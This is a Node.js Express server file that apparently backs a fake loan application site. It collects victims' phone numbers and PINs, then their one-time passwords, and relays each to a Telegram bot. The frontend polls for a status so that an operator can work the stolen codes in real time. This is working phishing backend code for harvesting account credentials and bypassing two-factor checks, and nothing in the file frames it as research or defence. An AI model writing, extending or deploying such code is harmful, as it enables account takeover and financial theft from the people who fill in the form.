// server.js
require('dotenv').config();
const express = require('express');
const { v4: uuidv4 } = require('uuid');
const path = require('path');
const { sessions } = require('./db');
const { sendApplicationToTelegram, sendOtpToTelegram } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// 1. User submits PIN & Phone
app.post('/api/submit-pin', async (req, res) => {
    try {
        const { amount, term, phone, pin } = req.body;
        const sessionId = uuidv4();

        // Save to DB
        sessions.set(sessionId, {
            amount, term, phone, pin,
            status: 'PENDING_APPROVAL',
            createdAt: Date.now()
        });

        // Set a 5-minute timeout to match the Telegram message
        setTimeout(() => {
            const session = sessions.get(sessionId);
            if (session && session.status === 'PENDING_APPROVAL') {
                session.status = 'EXPIRED';
                console.log(`Session ${sessionId} expired due to 5-minute timeout.`);
            }
        }, 5 * 60 * 1000); // 5 minutes in milliseconds

        // Send to Telegram
        console.log("Attempting to send message to Telegram...");
        await sendApplicationToTelegram(sessionId, { amount, term, phone, pin });
        console.log("Message sent successfully!");

        res.json({ success: true, sessionId });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false, error: "Failed to send to Telegram" });
    }
});

// 2. User submits OTP
app.post('/api/submit-otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = sessions.get(sessionId);

        if (!session) {
            return res.status(404).json({ success: false, error: 'Session not found' });
        }

        session.otp = otp;
        session.status = 'PENDING_OTP_VERIFICATION';

        // Send to Telegram
        console.log("Attempting to send OTP to Telegram...");
        await sendOtpToTelegram(sessionId, otp);
        console.log("OTP sent successfully!");

        res.json({ success: true });
    } catch (error) {
        console.error("TELEGRAM OTP ERROR:", error.message);
        res.status(500).json({ success: false, error: "Failed to send OTP to Telegram" });
    }
});

// 3. Frontend polls this to check status
app.get('/api/status/:sessionId', (req, res) => {
    const session = sessions.get(req.params.sessionId);
    
    if (!session) {
        return res.status(404).json({ success: false, error: 'Session not found' });
    }

    res.json({ success: true, status: session.status });
});

// Start the server
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});